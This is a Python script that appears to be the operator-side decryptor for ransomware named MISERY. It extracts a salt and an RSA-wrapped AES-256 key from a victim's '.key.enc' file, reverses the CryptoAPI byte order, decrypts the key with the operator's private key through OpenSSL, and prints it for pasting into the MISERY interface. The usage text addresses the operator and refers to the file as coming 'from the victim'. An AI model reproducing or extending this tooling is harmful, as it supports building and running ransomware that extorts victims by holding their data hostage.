#!/usr/bin/env python3
"""
MISERY Key File Decryptor
Extracts the raw AES-256 key from a MISERY .key.enc file
using the RSA-2048 private key.

Usage:
    python3 decrypt_key.py <keyfile> <private_key.pem>

Output:
    The 64-char hex string you paste into MISERY's GUI to decrypt files.
"""

import sys
import re
import subprocess
import tempfile
import os


def parse_key_file(path):
    """Parse MISERY key file, extract salt and RSA-wrapped key."""
    with open(path, "r") as f:
        content = f.read()

    # Extract salt hex (after "SALT" label)
    salt_match = re.search(r'SALT\s*:\s*([0-9A-Fa-f]+)', content)
    if not salt_match:
        print("ERROR: Could not find SALT in key file")
        sys.exit(1)
    salt_hex = salt_match.group(1)

    # Extract wrapped key hex (after "KEY" label)
    key_match = re.search(r'KEY\s*:\s*([0-9A-Fa-f]+)', content)
    if not key_match:
        print("ERROR: Could not find KEY in key file")
        sys.exit(1)
    wrapped_hex = key_match.group(1)

    # Verify magic
    magic_match = re.search(r'MAGIC:\s*([0-9A-Fa-f]+)', content)
    if magic_match:
        magic = int(magic_match.group(1), 16)
        if magic != 0x4D535259:
            print(f"WARNING: Unexpected magic 0x{magic:08X} (expected 0x4D535259 'MSRY')")

    return salt_hex, wrapped_hex


def rsa_decrypt_oaep(wrapped_hex, private_key_path):
    """
    Decrypt RSA-OAEP wrapped key using OpenSSL.

    CRITICAL: Windows CryptoAPI stores RSA ciphertext in LITTLE-ENDIAN
    byte order, but OpenSSL expects BIG-ENDIAN. We must reverse the
    byte array before decrypting.
    """
    wrapped_bytes = bytes.fromhex(wrapped_hex)

    # Reverse byte order: CryptoAPI (little-endian) -> OpenSSL (big-endian)
    wrapped_bytes_be = wrapped_bytes[::-1]

    # Write reversed ciphertext to temp file
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as tmp:
        tmp.write(wrapped_bytes_be)
        tmp_path = tmp.name

    try:
        result = subprocess.run(
            [
                "openssl", "pkeyutl",
                "-decrypt",
                "-inkey", private_key_path,
                "-pkeyopt", "rsa_padding_mode:oaep",
                "-pkeyopt", "rsa_oaep_md:sha1",
                "-in", tmp_path,
            ],
            capture_output=True,
        )

        if result.returncode != 0:
            print(f"ERROR: OpenSSL decryption failed:\n{result.stderr.decode()}")
            sys.exit(1)

        return result.stdout
    finally:
        os.unlink(tmp_path)


def main():
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <keyfile> <private_key.pem>")
        print(f"  keyfile       - The misery.key.enc file from the victim")
        print(f"  private_key   - Your RSA-2048 private key (PEM)")
        sys.exit(1)

    keyfile = sys.argv[1]
    privkey = sys.argv[2]

    if not os.path.exists(keyfile):
        print(f"ERROR: Key file not found: {keyfile}")
        sys.exit(1)
    if not os.path.exists(privkey):
        print(f"ERROR: Private key not found: {privkey}")
        sys.exit(1)

    print(f"[*] Parsing key file: {keyfile}")
    salt_hex, wrapped_hex = parse_key_file(keyfile)
    print(f"[+] Salt ({len(salt_hex)//2} bytes): {salt_hex}")
    print(f"[+] Wrapped key: {len(wrapped_hex)//2} bytes")

    print(f"[*] Decrypting with RSA-OAEP using: {privkey}")
    raw_key = rsa_decrypt_oaep(wrapped_hex, privkey)

    if len(raw_key) != 32:
        print(f"WARNING: Expected 32-byte key, got {len(raw_key)} bytes")

    hex_key = raw_key.hex().upper()

    print()
    print("=" * 60)
    print("  DECRYPTION KEY (paste into MISERY GUI):")
    print(f"  {hex_key}")
    print("=" * 60)
    print()
    print(f"[+] Salt: {salt_hex}")
    print(f"[+] Key length: {len(raw_key)} bytes ({len(hex_key)} hex chars)")


if __name__ == "__main__":
    main()
